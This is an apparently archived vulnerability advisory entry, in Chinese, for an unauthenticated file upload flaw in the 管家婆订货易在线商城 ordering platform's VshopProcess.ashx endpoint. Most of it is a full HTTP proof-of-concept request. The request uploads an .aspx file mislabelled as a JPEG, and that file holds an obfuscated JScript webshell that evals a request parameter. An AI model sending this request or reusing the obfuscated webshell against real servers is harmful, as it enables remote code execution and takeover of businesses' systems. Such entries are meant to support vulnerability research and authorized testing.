---
title: 管家婆订货易在线商城 /API/VshopProcess.ashx 文件 action 参数 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: 管家婆订货易在线商城
published: '2024-05-24'
poc: Public
language: http
source: https://gobysec.net/updates#guanJiaPo
biupoc_url: https://poc.biu.life/ti/cmD-lc4fvGqZ3gnTs7awQwuOcq7R0fW52hfB0FVvkq7rabfQyrBKvARVeYBXdRenKPK3bp0Tf7n_-b8nmQH0zIr-1h-BX3cF99hjmk-m3olBIlR5RRnPlpN3nsPRTk-1XpmYPKRJFiF5jf5r2nC6ut0v5tZ-
references:
- https://gobysec.net/updates#guanJiaPo
---

# 管家婆订货易在线商城 /API/VshopProcess.ashx 文件 action 参数 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cmD-lc4fvGqZ3gnTs7awQwuOcq7R0fW52hfB0FVvkq7rabfQyrBKvARVeYBXdRenKPK3bp0Tf7n_-b8nmQH0zIr-1h-BX3cF99hjmk-m3olBIlR5RRnPlpN3nsPRTk-1XpmYPKRJFiF5jf5r2nC6ut0v5tZ-) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：管家婆订货易在线商城
- **收录日期**：2024-05-24
- **PoC 状态**：Public

## 描述

任我行率先针对中小企业推出了管家婆进销存、财务一体化软件。管家婆订货易在线商城是一款帮助传统企业构建专属的B2B订货平台的产品。该平台集成了PC、微信、APP、小程序、H5商城等多个网络渠道，可以无缝对接线下的管家婆ERP系统管家婆订货易在线商城VshopProcess.ashx接口处存在任意文件上传漏洞，未经身份认证的攻击者可以通过该漏洞，上传恶意后门文件，深入利用可造成代码执行和服务器失陷。

## PoC

```http
POST /API/VshopProcess.ashx?action=PostFileImg HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 992
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryirk5kyptosrklo8s
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, likeGecko) Chrome/57.0.578.100 Safari/537.36

------WebKitFormBoundaryirk5kyptosrklo8s
Content-Disposition: form-data; name="fileup1i"; filename="pol0qqmknz.aspx"
Content-Type: image/jpeg

<%@Page Language="Jscript"%>
<%eval(System.Text.Encoding.GetEncoding(936).GetString(System.Convert.FromBase64String('MzYwN'+'jA7dm'+'FyIHN'+'hZmU9'+''+System.Text.Encoding.GetEncoding(936).GetString(System.Convert.FromBase64String('SQ=='))+System.Text.Encoding.GetEncoding(936).GetString(System.Convert.FromBase64String('bg=='))+char(0x271-0x21b)+System.Text.Encoding.GetEncoding(936).GetString(System.Convert.FromBase64String('dQ=='))+char(0x250-0x1ed)+''+''+System.Text.Encoding.GetEncoding(936).GetString(System.Convert.FromBase64String('Mg=='))+char(267-197)+char(0x1874b/0x397)+System.Text.Encoding.GetEncoding(936).GetString(System.Convert.FromBase64String('Wg=='))+char(0xde17/0x2ad)+''+'I7ZXZ'+'hbChS'+'ZXF1Z'+'XN0Lk'+'l0ZW1'+'bJ2Rh'+'eWluZ'+'yddLC'+'BzYWZ'+'lKTsx'+'MDgxO'+'DA7'+'')));%>

------WebKitFormBoundaryirk5kyptosrklo8s--
```

独立文件：[`pocs/2024/2024_管家婆订货易在线商城-api-vshopprocess-ashx-文件-action-参数-文件上传漏洞.http`](../../pocs/2024/2024_管家婆订货易在线商城-api-vshopprocess-ashx-文件-action-参数-文件上传漏洞.http)


## 参考链接

- https://gobysec.net/updates#guanJiaPo
